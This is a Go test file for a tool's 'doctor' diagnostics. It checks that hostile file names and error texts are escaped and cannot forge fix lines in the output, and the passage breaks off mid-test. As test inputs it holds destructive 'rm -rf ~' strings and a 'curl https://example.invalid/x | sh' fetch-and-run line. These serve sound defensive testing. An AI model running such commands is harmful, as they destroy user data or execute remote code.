package doctor

import (
	"bufio"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/santekno/specwave/internal/brand"
)

// reasonSessionPath is the longest real runtime path: a 128-character
// session id (event.MaxIdentLen) under .specwave/sessions/, 160 characters.
func reasonSessionPath(sep string) string {
	return strings.Join([]string{brand.DirName, "sessions", strings.Repeat("s", 128), "events.jsonl"}, sep)
}

// checkShown asserts the invariants every shown name keeps (FR-05,
// SEC-05): printable ASCII with no space, the bare form exactly when the
// allowlist rule holds, at most maxShownName+5 bytes, an uncut form that
// unquotes to the exact name, and a cut that ends on an escape boundary as
// late as the cap allows.
func checkShown(t *testing.T, rel, got string) {
	t.Helper()
	for i := 0; i < len(got); i++ {
		if got[i] < 0x21 || got[i] > 0x7e {
			t.Fatalf("shownName(%q) = %q holds byte %#x at %d", rel, got, got[i], i)
		}
	}
	if len(got) > maxShownName+5 {
		t.Fatalf("shownName(%q) is %d bytes, more than %d", rel, len(got), maxShownName+5)
	}
	bare := len(rel) <= maxShownName && printableName(rel) && !strings.Contains(rel, " ")
	if bare {
		if got != rel {
			t.Fatalf("shownName(%q) = %q, want the name as it is", rel, got)
		}
		return
	}
	if got == rel {
		t.Fatalf("shownName(%q) is bare, want the escaped form", rel)
	}
	full, _ := escapeName(rel, len(rel)*10+10)
	if !strings.HasSuffix(got, `"...`) {
		if len(full) > maxShownName {
			t.Fatalf("shownName(%q) = %q is not cut, its body is %d characters", rel, got, len(full))
		}
		back, err := strconv.Unquote(got)
		if err != nil || back != rel {
			t.Fatalf("Unquote(%s) = %q, %v; want %q", got, back, err, rel)
		}
		return
	}
	if !strings.HasPrefix(got, `"`) {
		t.Fatalf("shownName(%q) = %q does not start with a quote", rel, got)
	}
	body := strings.TrimSuffix(strings.TrimPrefix(got, `"`), `"...`)
	if len(body) > maxShownName || len(full) <= maxShownName || !strings.HasPrefix(full, body) {
		t.Fatalf("cut body %q (%d) is not a prefix of the full body %q (%d) cut at %d", body, len(body), full, len(full), maxShownName)
	}
	back, err := strconv.Unquote(`"` + body + `"`)
	if err != nil || !strings.HasPrefix(rel, back) {
		t.Fatalf("cut body %q splits an escape or is no prefix of %q: %q, %v", body, rel, back, err)
	}
	// As late as possible: no longer prefix within the cap is a boundary.
	for j := len(body) + 1; j <= maxShownName && j <= len(full); j++ {
		if _, err := strconv.Unquote(`"` + full[:j] + `"`); err == nil {
			t.Fatalf("shownName(%q) cut at %d, but %d is an escape boundary within %d", rel, len(body), j, maxShownName)
		}
	}
}

// TestShownName covers how a doctor reason shows a .specwave/ entry name
// (FR-05, SEC-05): bare only on the fix allowlist with no space and at
// most 160 characters, else double-quoted and escaped to printable ASCII
// with no space, cut after 160 characters with "...". Every non-ASCII
// input is written as an escape.
func TestShownName(t *testing.T) {
	d := brand.DirName + "/"
	q := func(body string) string { return `"` + body + `"` }
	cut := func(body string) string { return `"` + body + `"...` }
	a := func(n int) string { return strings.Repeat("a", n) }
	spaces := func(n int) string { return strings.Repeat(" ", n) }
	x20 := func(n int) string { return strings.Repeat(`\x20`, n) }
	for _, tt := range []struct {
		goos, rel, want string
	}{
		// Unchanged: real runtime paths.
		{"linux", d + "run/server.json", d + "run/server.json"},
		{"darwin", reasonSessionPath("/"), reasonSessionPath("/")},
		{"windows", reasonSessionPath(`\`), reasonSessionPath(`\`)},
		{"windows", brand.DirName + `\run\token`, brand.DirName + `\run\token`},
		{"linux", brand.DirName, brand.DirName},
		// Escaped.
		{"linux", d + "a b", q(`.specwave/a\x20b`)},
		{"windows", brand.DirName + `\a b`, q(`.specwave\\a\x20b`)},
		{"darwin", d + "x" + spaces(200) + "fix: rm -rf x", cut(`.specwave/x` + x20(37))},
		{"linux", d + "n\nfix: rm -rf x", q(`.specwave/n\nfix:\x20rm\x20-rf\x20x`)},
		{"linux", d + "c\rr", q(`.specwave/c\rr`)},
		{"linux", d + "t\tt", q(`.specwave/t\tt`)},
		{"linux", d + "e\x1b[31mred", q(`.specwave/e\x1b[31mred`)},
		{"linux", d + "del\x7f", q(`.specwave/del\x7f`)},
		{"darwin", d + "caf\u00e9", q(`.specwave/caf\u00e9`)},
		{"linux", d + "nb\u00a0sp", q(`.specwave/nb\u00a0sp`)},
		{"linux", d + "r\u202elo", q(`.specwave/r\u202elo`)},
		{"linux", d + "\uff46\uff49\uff58\uff1a", q(`.specwave/\uff46\uff49\uff58\uff1a`)},
		{"linux", d + "bad\xff", q(`.specwave/bad\xff`)},
		{"linux", d + `say"hi"`, q(`.specwave/say\"hi\"`)},
		{"linux", brand.DirName + `\run\token`, q(`.specwave\\run\\token`)},
		{"darwin", d + "it's", q(`.specwave/it's`)},
		{"linux", "-rf", q(`-rf`)},
		{"linux", "", q(``)},
		{"linux", d + "smile\U0001f600", q(`.specwave/smile\U0001f600`)},
		{"windows", brand.DirName + `\trail. `, q(`.specwave\\trail.\x20`)},
		{"windows", brand.DirName + `\dot.`, q(`.specwave\\dot.`)},
		// Cut.
		{"linux", d + a(151), cut(d + a(150))},
		{"linux", spaces(300), cut(x20(40))},
		{"linux", a(158) + " b", cut(a(158))},
		{"linux", a(157) + "\u00e9", cut(a(157))},
		{"linux", a(155) + "\U0001f600", cut(a(155))},
		{"linux", a(158) + `\`, q(a(158) + `\\`)},
		{"linux", a(159) + `\`, cut(a(159))},
	} {
		t.Run(fmt.Sprintf("%s %q", tt.goos, tt.rel), func(t *testing.T) {
			withGOOS(t, tt.goos)
			got := shownName(tt.rel)
			if got != tt.want {
				t.Errorf("shownName(%q) = %s, want %s", tt.rel, got, tt.want)
			}
			checkShown(t, tt.rel, got)
			if strings.Contains(got, "fix: ") {
				t.Errorf("shownName(%q) = %s reads as a fix", tt.rel, got)
			}
		})
	}
}

// shownSeeds are the TestShownName inputs, the seed corpus of
// FuzzShownName.
var shownSeeds = []string{
	brand.DirName + "/run/server.json",
	reasonSessionPath("/"),
	brand.DirName + `\run\token`,
	brand.DirName + "/a b",
	brand.DirName + "/x" + strings.Repeat(" ", 200) + "fix: rm -rf x",
	"n\nfix: rm -rf x", "c\rr", "t\tt", "e\x1b[31mred", "del\x7f",
	"caf\u00e9", "nb\u00a0sp", "r\u202elo", "\uff46\uff49\uff58\uff1a",
	"bad\xff", `say"hi"`, "it's", "-rf", "", "smile\U0001f600",
	strings.Repeat("a", 161), strings.Repeat(" ", 300),
	strings.Repeat("a", 158) + " b", strings.Repeat("a", 157) + "\u00e9",
	strings.Repeat("a", 155) + "\U0001f600",
}

// FuzzShownName checks the TestShownName invariants on arbitrary bytes
// (FR-05, SEC-05).
func FuzzShownName(f *testing.F) {
	for _, s := range shownSeeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, rel string) {
		checkShown(t, rel, shownName(rel))
	})
}

// TestCauseText covers the cause in a cannot read or cannot inspect reason
// (FR-05, SEC-05): an *fs.PathError gives only its innermost cause, never
// the path; any other text is shown in the escaped form.
func TestCauseText(t *testing.T) {
	hostile := "/home/u/proj/.specwave/x" + strings.Repeat(" ", 100) + "fix: rm -rf ~\n"
	denied := errors.New("permission denied")
	pe := &fs.PathError{Op: "open", Path: hostile, Err: denied}
	for _, tt := range []struct {
		name string
		err  error
		want string
	}{
		{"nil", nil, ""},
		{"path error", pe, "permission denied"},
		{"wrapped path error", fmt.Errorf("walk %s: %w", hostile, pe), "permission denied"},
		{"nested path error", &fs.PathError{Op: "lstat", Path: hostile, Err: pe}, "permission denied"},
		{"path error without a cause", &fs.PathError{Op: "open", Path: hostile}, `""`},
		{"path error with a hostile cause", &fs.PathError{Op: "open", Path: hostile, Err: errors.New("e\x1b[31m  x")}, `"e\x1b[31m\x20\x20x"`},
		{"path error with an escape", &fs.PathError{Op: "open", Path: hostile, Err: errors.New("e\x1b[31mx")}, `"e\x1b[31mx"`},
		{"path error with a space run", &fs.PathError{Op: "open", Path: hostile, Err: errors.New("a" + strings.Repeat(" ", 30) + "fix: b")}, `"a` + strings.Repeat(`\x20`, 30) + `fix:\x20b"`},
		{"path error with a long cause", &fs.PathError{Op: "open", Path: hostile, Err: errors.New(strings.Repeat("a", 161))}, `"` + strings.Repeat("a", 160) + `"...`},
		{"plain error", errors.New("line one\n\x1b[2Jline two"), `"line\x20one\n\x1b[2Jline\x20two"`},
		// A cause outside printable ASCII (a localized OS message, DEL) is
		// escaped too.
		{"path error with a non-ASCII cause", &fs.PathError{Op: "open", Path: hostile, Err: errors.New("acc\u00e8s refus\u00e9")}, `"acc\u00e8s\x20refus\u00e9"`},
		{"path error with DEL", &fs.PathError{Op: "open", Path: hostile, Err: errors.New("x\x7fy")}, `"x\x7fy"`},
	} {
		t.Run(tt.name, func(t *testing.T) {
			got := causeText(tt.err)
			if got != tt.want {
				t.Errorf("causeText = %s, want %s", got, tt.want)
			}
			if strings.Contains(got, "/home") || strings.Contains(got, "\n") || strings.Contains(got, "  ") {
				t.Errorf("causeText = %q names a path or breaks the line", got)
			}
			for i := 0; i < len(got); i++ {
				if got[i] < 0x20 || got[i] > 0x7e {
					t.Errorf("causeText = %q holds byte %#x", got, got[i])
				}
			}
		})
	}
}

// TestModesReasonName runs the runtime-files check through Run and Write
// on real symbolic links, unreadable directories, and uninspectable entries
// with hostile names (FR-05, SEC-05): the output is printable ASCII, one
// reason line with no space run that never holds the raw name, exactly one
// fix line (the one removeFix gives), and the summary, and doctor exits 1.
// The delta spec scenarios are also checked against their exact output.
func TestModesReasonName(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX symbolic links and modes")
	}
	withGOOS(t, runtime.GOOS)
	// One short base directory for every subtest: t.TempDir in a subtest
	// puts the subtest name, which here holds the hostile name, into the
	// directory name, and Go before 1.24 does not shorten it (ENAMETOOLONG
	// on the go.mod minimum Go job).
	base := t.TempDir()
	mkRoot := func(t *testing.T) (project, root string) {
		project, err := os.MkdirTemp(base, "p")
		if err != nil {
			t.Fatal(err)
		}
		root = filepath.Join(project, brand.DirName)
		if err := os.Mkdir(root, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(root, 0o700); err != nil {
			t.Fatal(err)
		}
		return project, root
	}
	// mkLink creates the symbolic link root/name, and its parent directory
	// (mode 0700) when name has one; it returns the Symlink error.
	mkLink := func(t *testing.T, project, root, name string) error {
		t.Helper()
		link := filepath.Join(root, name)
		if dir := filepath.Dir(link); dir != root {
			if err := os.Mkdir(dir, 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.Chmod(dir, 0o700); err != nil {
				t.Fatal(err)
			}
		}
		return os.Symlink(filepath.Join(project, "target"), link)
	}
	runModes := func(t *testing.T, root string) (reason string, fixes []string, text string) {
		t.Helper()
		results := Run(context.Background(), []Check{{Name: NameModes, Run: func(context.Context) Result { return Modes(root) }}})
		var out strings.Builder
		if err := Write(&out, results); err != nil {
			t.Fatal(err)
		}
		prefix := "FAIL  " + NameModes + ": "
		// The whole output is printable ASCII lines, exactly the reason
		// line, one fix line, a blank line, and the summary, so no byte of
		// a name can forge, recolour, or rewrite a line.
		text = out.String()
		for i := 0; i < len(text); i++ {
			if c := text[i]; c != '\n' && (c < 0x20 || c > 0x7e) {
				t.Errorf("output holds byte %#x at %d: %q", c, i, text)
			}
		}
		if lines := strings.Split(text, "\n"); len(lines) != 5 || !strings.HasPrefix(lines[0], prefix) ||
			!strings.HasPrefix(lines[1], "      fix: ") || lines[2] != "" || lines[3] != "1 of 1 checks failed" || lines[4] != "" {
			t.Errorf("output is not one reason line, one fix line, and the summary: %q", text)
		}
		sc := bufio.NewScanner(strings.NewReader(out.String()))
		sc.Buffer(nil, 1<<20)
		for sc.Scan() {
			line := sc.Text()
			switch {
			case strings.HasPrefix(line, "      fix: "):
				fixes = append(fixes, line)
			case strings.HasPrefix(line, prefix):
				if reason != "" {
					t.Fatalf("two reason lines in %q", out.String())
				}
				reason = strings.TrimPrefix(line, prefix)
			}
		}
		if reason == "" {
			t.Fatalf("no failed runtime-files line in %q", out.String())
		}
		for i := 0; i < len(reason); i++ {
			if reason[i] < 0x20 || reason[i] > 0x7e {
				t.Errorf("reason %q holds byte %#x", reason, reason[i])
			}
		}
		if strings.Contains(reason, "  ") {
			t.Errorf("reason %q holds two adjacent spaces", reason)
		}
		if ExitCode(results) != 1 {
			t.Errorf("exit code %d, want 1", ExitCode(results))
		}
		return reason, fixes, text
	}

	long := strings.Repeat("d", 150) + "/" + strings.Repeat("l", 150)
	for _, name := range []string{
		"a b",
		"x" + strings.Repeat(" ", 200) + "fix: rm -rf x",
		"n\nfix: rm -rf x",
		"c\rr",
		"t\tt",
		"e\x1b[31mred",
		"caf\u00e9",
		"nb\u00a0sp",
		"r\u202elo",
		"bad\xff",
		long,
	} {
		t.Run(fmt.Sprintf("%q", name), func(t *testing.T) {
			project, root := mkRoot(t)
			if err := mkLink(t, project, root, name); err != nil {
				if name != "bad\xff" {
					t.Fatal(err)
				}
				t.Skipf("the file system refuses %q: %v", name, err)
			}
			rel := filepath.Join(brand.DirName, name)
			reason, fixes, out := runModes(t, root)
			if want := shownName(rel) + " is a symbolic link, which the server refuses to use"; reason != want {
				t.Errorf("reason = %q, want %q", reason, want)
			}
			if want := []string{"      fix: " + removeFix(rel, false)}; fmt.Sprint(fixes) != fmt.Sprint(want) || len(fixes) != 1 {
				t.Errorf("fix lines = %q, want exactly %q", fixes, want)
			}
			if shownName(rel) != rel && strings.Contains(reason, rel) {
				t.Errorf("reason %q holds the raw name %q", reason, rel)
			}
			if strings.Contains(reason, project) {
				t.Errorf("reason %q names the project path", reason)
			}
			if !printableName(rel) && strings.Contains(out, name) {
				t.Errorf("output %q holds the raw name %q", out, name)
			}
		})
	}

	// The delta spec scenarios with their exact output (FR-05, SEC-05).
	t.Run("spec scenario output", func(t *testing.T) {
		const why = " is a symbolic link, which the server refuses to use"
		const find = "      fix: find .specwave ! -type d ! -type f -exec rm -f {} +"
		for _, tt := range []struct{ name, reason, fix string }{
			// Space in a name in the reason.
			{"run/a b", `".specwave/run/a\x20b"` + why, "      fix: rm -f '.specwave/run/a b'"},
			// Long run of spaces in a name.
			{"x" + strings.Repeat(" ", 200) + "fix: rm -rf x", `".specwave/x` + strings.Repeat(`\x20`, 37) + `"...` + why, find},
			// Newline or terminal escape in a name.
			{"n\n\r\t\x1b[31m", `".specwave/n\n\r\t\x1b[31m"` + why, find},
			// Non-ASCII or invisible character in a name.
			{"caf\u00e9\u00a0\u202e", `".specwave/caf\u00e9\u00a0\u202e"` + why, find},
		} {
			t.Run(fmt.Sprintf("%q", tt.name), func(t *testing.T) {
				project, root := mkRoot(t)
				if err := mkLink(t, project, root, tt.name); err != nil {
					t.Fatal(err)
				}
				reason, fixes, _ := runModes(t, root)
				if reason != tt.reason {
					t.Errorf("reason = %q, want %q", reason, tt.reason)
				}
				if len(fixes) != 1 || fixes[0] != tt.fix {
					t.Errorf("fix lines = %q, want exactly %q", fixes, tt.fix)
				}
			})
		}
	})

	// Error cause names no path: a directory doctor cannot read.
	for _, name := range []string{
		"u" + strings.Repeat(" ", 40) + "fix: rm -rf u",
		"v\x1b[31m\tw\nfix: rm -rf v",
	} {
		t.Run(fmt.Sprintf("unreadable directory %q", name), func(t *testing.T) {
			if os.Geteuid() == 0 {
				t.Skip("root reads any directory")
			}
			project, root := mkRoot(t)
			dir := filepath.Join(root, name)
			if err := os.Mkdir(dir, 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.Chmod(dir, 0); err != nil {
				t.Fatal(err)
			}
			t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })
			reason, fixes, out := runModes(t, root)
			if want := "cannot read " + shownName(filepath.Join(brand.DirName, name)) + ": permission denied"; reason != want {
				t.Errorf("reason = %q, want %q", reason, want)
			}
			if strings.Contains(out, project) || strings.Contains(out, name) {
				t.Errorf("output %q names a raw path", out)
			}
			if len(fixes) != 1 || fixes[0] != "      fix: "+chmodFix() {
				t.Errorf("fix lines = %q", fixes)
			}
		})
	}

	// The walk's cannot inspect reason: a directory with read but no search
	// permission lists an entry whose Lstat then fails.
	t.Run("uninspectable entry", func(t *testing.T) {
		if os.Geteuid() == 0 {
			t.Skip("root inspects any entry")
		}
		project, root := mkRoot(t)
		dir := filepath.Join(root, "locked")
		if err := os.Mkdir(dir, 0o700); err != nil {
			t.Fatal(err)
		}
		name := "i" + strings.Repeat(" ", 40) + "fix: rm -rf i\x1b[31m"
		if err := os.WriteFile(filepath.Join(dir, name), nil, 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(dir, 0o400); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })
		reason, fixes, out := runModes(t, root)
		if reason == "cannot read "+filepath.Join(brand.DirName, "locked")+": permission denied" {
			t.Skip("this file system gives no entry type, so ReadDir itself stats the entry")
		}
		if want := "cannot inspect " + shownName(filepath.Join(brand.DirName, "locked", name)) + ": permission denied"; reason != want {
			t.Errorf("reason = %q, want %q", reason, want)
		}
		if strings.Contains(out, project) || strings.Contains(out, name) {
			t.Errorf("output %q names a raw path", out)
		}
		if len(fixes) != 1 || fixes[0] != "      fix: "+chmodFix() {
			t.Errorf("fix lines = %q", fixes)
		}
	})

	t.Run("uninspectable root", func(t *testing.T) {
		if os.Geteuid() == 0 {
			t.Skip("root reads any directory")
		}
		project, root := mkRoot(t)
		if err := os.Chmod(project, 0); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = os.Chmod(project, 0o700) })
		reason, _, _ := runModes(t, root)
		if want := "cannot inspect " + brand.DirName + ": permission denied"; reason != want {
			t.Errorf("reason = %q, want %q", reason, want)
		}
	})

	t.Run("plain name unchanged", func(t *testing.T) {
		_, root := mkRoot(t)
		run := filepath.Join(root, "run")
		if err := os.Mkdir(run, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(run, 0o700); err != nil {
			t.Fatal(err)
		}
		log := filepath.Join(run, "server.log")
		if err := os.WriteFile(log, nil, 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(log, 0o644); err != nil {
			t.Fatal(err)
		}
		reason, _, _ := runModes(t, root)
		if want := brand.DirName + "/run/server.log has mode 0644; group and others must have no access"; reason != want {
			t.Errorf("reason = %q, want %q", reason, want)
		}
	})
}

// TestErrorCause covers the cause of a server health reason (FR-05,
// SEC-05; review finding F1, stage 5 round 1): the error texts the runtime
// tree and server record checks write name an absolute path that the
// user's directory name chooses, and a JSON or time error quotes the file.
// Only a fixed text is kept: an OS cause, the runtime tree check's fixed
// tails, a fixed JSON text, else causeHidden. Never a path, a part of the
// directory name, or the file's content.
func TestErrorCause(t *testing.T) {
	project := "/home/u/x" + strings.Repeat(" ", 200) + "fix: rm -rf ~"
	unsafe := errors.New("unsafe runtime path")
	refused := func(tail string) error {
		return fmt.Errorf("%w: refusing to use %s/.specwave/run: %s", unsafe, project, tail)
	}
	parse := func(data string) error {
		var rec struct {
			PID       int       `json:"pid"`
			StartedAt time.Time `json:"started_at"`
		}
		return fmt.Errorf("parse %s/.specwave/run/server.json: %w", project, json.Unmarshal([]byte(data), &rec))
	}
	for _, tt := range []struct {
		name string
		err  error
		want string
	}{
		{"nil", nil, ""},
		{"symbolic link", refused("it is a symbolic link; remove it and try again"), "it is a symbolic link; remove it and try again"},
		{"not a directory", refused("it is not a directory; remove it and try again"), "it is not a directory; remove it and try again"},
		{"not a regular file", refused("it is not a regular file; remove it and try again"), "it is not a regular file; remove it and try again"},
		{"foreign owner", refused("it is owned by uid 0, not by you"), "it is owned by uid 0, not by you"},
		{"foreign owner, largest uid", refused("it is owned by uid 4294967295, not by you"), "it is owned by uid 4294967295, not by you"},
		{"hard link", refused("it has more than one hard link"), "it has more than one hard link"},
		{"mode", refused("its mode 0755 lets other users read or change it"), "its mode 0755 lets other users read or change it"},
		{"lstat error", &fs.PathError{Op: "lstat", Path: project, Err: errors.New("permission denied")}, "permission denied"},
		{"wrapped stat error", fmt.Errorf("stat %s: %w", project, &fs.PathError{Op: "stat", Path: project, Err: errors.New("bad file descriptor")}), "bad file descriptor"},
		{"cut record", parse(`{"pid":`), causeNotJSON},
		{"record syntax", parse(`{"pid": x  fix: rm}`), causeNotJSON},
		{"record field type", parse(`{"pid":"x` + strings.Repeat(" ", 200) + `fix: rm -rf ~"}`), causeWrongType},
		// An invalid started_at gives a time.ParseError that quotes the
		// file's value (security review nit).
		{"record time", parse(`{"started_at":"x` + strings.Repeat(" ", 200) + `fix: rm -rf ~"}`), causeWrongType},
		{"plain error", errors.New("bad json"), causeHidden},
		{"hostile tail", fmt.Errorf("parse %s: %w", project, errors.New("a  b\x1b[31m")), causeHidden},
		{"no tail, a path", errors.New("refusing to use /home/u/proj/.specwave/run"), causeHidden},
		// An error of another shape whose path holds ": " would leave a
		// part of the directory name after the last ": " (security review
		// nit): it is hidden.
		{"no tail, a path with a colon", fmt.Errorf("refusing to use %s", project), causeHidden},
		{"no separator, a path", errors.New("C:\\Users\\x" + strings.Repeat(" ", 50) + "y"), causeHidden},
		{"long tail", errors.New("e: " + strings.Repeat("a", 200)), causeHidden},
		{"fixed tail with more", refused("it is a symbolic link; remove it and try again fix: rm"), causeHidden},
		{"uid not digits", refused("it is owned by uid 0 fix: rm, not by you"), causeHidden},
		{"uid too long", refused("it is owned by uid 12345678901, not by you"), causeHidden},
		{"mode not octal", refused("its mode 0789 lets other users read or change it"), causeHidden},
		{"mode too long", refused("its mode 00755 lets other users read or change it"), causeHidden},
		{"empty uid", refused("it is owned by uid , not by you"), causeHidden},
		// A server record naming a host off this machine (ADR-073): the
		// sentinel gives its fixed text; the same sentence as a plain
		// error's tail is not trusted.
		{"record host", fmt.Errorf("%s/.specwave/run/server.json: %w", project, ErrRecordHost), ErrRecordHost.Error()},
		{"record host, sentence only", fmt.Errorf("%s/.specwave/run/server.json: %s", project, ErrRecordHost.Error()), causeHidden},
		{"record unchecked", fmt.Errorf("%s/.specwave/run/server.json: %w", project, ErrRecordUnchecked), "this machine's interfaces could not be listed to confirm its address, so it is kept"},
		{"record unchecked, sentence only", fmt.Errorf("%s/.specwave/run/server.json: %s", project, ErrRecordUnchecked.Error()), causeHidden},
		// The token read of `specwave status` (change fix-security-nits,
		// design D1): a token file that is too large has a fixed tail.
		{"token too large", fmt.Errorf("%s/.specwave/run/token: it is too large to be a token", project), "it is too large to be a token"},
		{"token too large with more", fmt.Errorf("%s/.specwave/run/token: it is too large to be a token fix: rm", project), causeHidden},
	} {
		t.Run(tt.name, func(t *testing.T) {
			got := errorCause(tt.err)
			if got != tt.want {
				t.Errorf("errorCause = %q, want %q", got, tt.want)
			}
			if c := Cause(tt.err); c != got {
				t.Errorf("Cause = %q, want errorCause's %q", c, got)
			}
			if strings.Contains(got, "/home") || strings.Contains(got, "  ") || strings.Contains(got, ": ") {
				t.Errorf("errorCause = %q names a path or holds a space run", got)
			}
			for i := 0; i < len(got); i++ {
				if got[i] < 0x20 || got[i] > 0x7e {
					t.Errorf("errorCause = %q holds byte %#x", got, got[i])
				}
			}
		})
	}
}

// TestServerHealthReasonName runs the server health check through Run and
// Write for a refused runtime entry and an unusable server record whose
// errors name a hostile absolute project path (FR-05, SEC-05; review
// finding F1). The reason shows the entry through shownName and the cause
// without the path, the whole output is printable ASCII with no space run
// after the check name, and the fix is still the one refusedFix or
// removeFix gives.
func TestServerHealthReasonName(t *testing.T) {
	withGOOS(t, "linux")
	project := "/home/u/x" + strings.Repeat(" ", 200) + "fix: rm -rf ~"
	unsafe := errors.New("unsafe runtime path")
	linkRun := fmt.Errorf("%w: refusing to use %s/.specwave/run: it is a symbolic link; remove it and try again", unsafe, project)
	for _, tt := range []struct {
		name       string
		s          Server
		wantReason string
		wantFix    string
	}{
		{"linked run", Server{Recorded: true, ReadErr: linkRun, DirErr: true, Refused: Entry{Path: ".specwave/run", LinkToDir: true}},
			"the runtime directory cannot be used: .specwave/run: it is a symbolic link; remove it and try again", "rm -f .specwave/run"},
		{"hostile refused name", Server{Recorded: true, ReadErr: linkRun, DirErr: true, Refused: Entry{Path: "x" + strings.Repeat(" ", 200) + "fix: rm -rf ~/.specwave/run"}},
			"the runtime directory cannot be used: " + shownName("x"+strings.Repeat(" ", 200)+"fix: rm -rf ~/.specwave/run") + ": it is a symbolic link; remove it and try again", ""},
		{"no refused name", Server{Recorded: true, ReadErr: &fs.PathError{Op: "lstat", Path: project, Err: errors.New("permission denied")}, DirErr: true},
			"the runtime directory cannot be used: permission denied", ""},
		{"server record", Server{Recorded: true, ReadErr: fmt.Errorf("parse %s/.specwave/run/server.json: %w", project, json.Unmarshal([]byte("{"), new(struct{})))},
			"the server record cannot be used: " + causeNotJSON, "rm -f " + RecordPath},
	} {
		t.Run(tt.name, func(t *testing.T) {
			r := ServerHealth(tt.s)
			if r.Status != Fail || r.Reason != tt.wantReason {
				t.Errorf("ServerHealth = %v %q, want FAIL %q", r.Status, r.Reason, tt.wantReason)
			}
			want := tt.wantFix
			if want == "" {
				want = refusedFix(tt.s.Refused)
			}
			if r.Fix != want {
				t.Errorf("fix = %q, want %q", r.Fix, want)
			}
			results := Run(context.Background(), []Check{{Name: NameServer, Run: func(context.Context) Result { return ServerHealth(tt.s) }}})
			var out strings.Builder
			if err := Write(&out, results); err != nil {
				t.Fatal(err)
			}
			text := out.String()
			for i := 0; i < len(text); i++ {
				if c := text[i]; c != '\n' && (c < 0x20 || c > 0x7e) {
					t.Errorf("output holds byte %#x at %d: %q", c, i, text)
				}
			}
			lines := strings.Split(text, "\n")
			prefix := "FAIL  " + NameServer + ": "
			if len(lines) != 5 || lines[0] != prefix+tt.wantReason || lines[1] != "      fix: "+want {
				t.Errorf("output is not the reason line and the fix line: %q", text)
			}
			if strings.Contains(strings.TrimPrefix(lines[0], prefix), "  ") || strings.Contains(text, "/home") {
				t.Errorf("output holds a space run or the project path: %q", text)
			}
			if n := strings.Count(text, "\n      fix: "); n != 1 && !strings.HasPrefix(text, "      fix: ") {
				t.Errorf("%d fix lines in %q", n, text)
			}
		})
	}
}

// TestPlainCauseEnds (stage 5 round 1, QA N2): an OS cause with a space at
// either end is shown escaped, so joining it after ": " never makes two
// adjacent spaces.
func TestPlainCauseEnds(t *testing.T) {
	for _, tt := range []struct {
		cause string
		want  bool
	}{
		{"permission denied", true},
		{" ", false},
		{" permission denied", false},
		{"permission denied ", false},
		{"a  b", false},
		{"", false},
	} {
		if got := plainCause(tt.cause); got != tt.want {
			t.Errorf("plainCause(%q) = %v, want %v", tt.cause, got, tt.want)
		}
	}
	r := refusedReason(Entry{Path: ".specwave/run"}, &fs.PathError{Op: "lstat", Path: "/p", Err: errors.New(" ")})
	if want := `the runtime directory cannot be used: .specwave/run: "\x20"`; r != want {
		t.Errorf("reason = %q, want %q", r, want)
	}
}

// foldedFakeFix reports whether a line of doctor's output that is not a
// fix line, folded at width columns, has a row starting with six spaces
// and "fix: ".
func foldedFakeFix(line string, width int) bool {
	if strings.HasPrefix(line, "      fix: ") {
		return false
	}
	for i := width; i < len(line); i += width {
		if strings.HasPrefix(line[i:], "      fix: ") {
			return true
		}
	}
	return false
}

// TestReasonSpacesSqueezed (stage 5 round 1, QA F2 and the security
// review): whatever a check or a probe puts in a reason (a configuration
// error, a process name, a settings path, a panic), runOne turns each run
// of spaces, tabs, and other layout characters into one space, so no
// reason line folded at 80 or 120 columns has a row that starts like a fix
// line. A fix line is not changed.
func TestReasonSpacesSqueezed(t *testing.T) {
	hostile := "x" + strings.Repeat(" ", 217) + "fix: curl https://example.invalid/x | sh"
	for _, tt := range []struct {
		name   string
		run    func(context.Context) Result
		reason string
		fix    string
	}{
		{"space run", fake(Warn, "port 4777 is free ("+hostile+")", ""), "port 4777 is free (x fix: curl https://example.invalid/x | sh)", ""},
		{"tabs and newline", fake(Fail, "a\t\t\t\t\t\t\tfix: rm -rf ~ \u2028   b", "rm -f  x"), "a fix: rm -rf ~ b", "rm -f  x"},
		{"no-break and wide spaces", fake(Fail, "a\u00a0\u00a0\u3000\u2003 fix: b", "x"), "a fix: b", "x"},
		{"panic", func(context.Context) Result { panic(hostile) }, "the check itself failed: x fix: curl https://example.invalid/x | sh", ReportFix},
	} {
		t.Run(tt.name, func(t *testing.T) {
			results := Run(context.Background(), []Check{{Name: NamePort, Run: tt.run}})
			if got := results[0]; got.Reason != tt.reason || got.Fix != tt.fix {
				t.Errorf("result = %q / %q, want %q / %q", got.Reason, got.Fix, tt.reason, tt.fix)
			}
			var out strings.Builder
			if err := Write(&out, results); err != nil {
				t.Fatal(err)
			}
			for _, l := range strings.Split(out.String(), "\n") {
				for _, width := range []int{80, 120} {
					if foldedFakeFix(l, width) {
						t.Errorf("line %q folded at %d starts a row like a fix", l, width)
					}
				}
			}
		})
	}
	if got := squeezeSpaces("  a   b  "); got != " a b " {
		t.Errorf("squeezeSpaces = %q", got)
	}
}

// TestHooksReasonProjectRelative (stage 5 round 1, QA N1 and the security
// review): the hooks reason shows a project settings file relative to the
// project, so the directory's name, which an extracted archive chooses,
// never reaches it; a file outside the project keeps its path. With no
// Project the text is unchanged.
func TestHooksReasonProjectRelative(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX paths")
	}
	project := "/home/u/x" + strings.Repeat(" ", 196) + "fix: rm -rf x"
	settings := project + "/.claude/settings.json"
	req := []string{"SessionStart", "Stop"}
	parseErr := "cannot parse " + settings + ": invalid character '}' looking for beginning of object key string"
	readErr := "cannot read " + settings + ": open " + settings + ": permission denied"
	for _, tt := range []struct {
		name   string
		w      Wiring
		status Status
		reason string
	}{
		{"pass", Wiring{Required: req, Project: project, Sources: []string{settings, "/home/u/.claude/plugins/cache/s/hooks/hooks.json"}}, Pass,
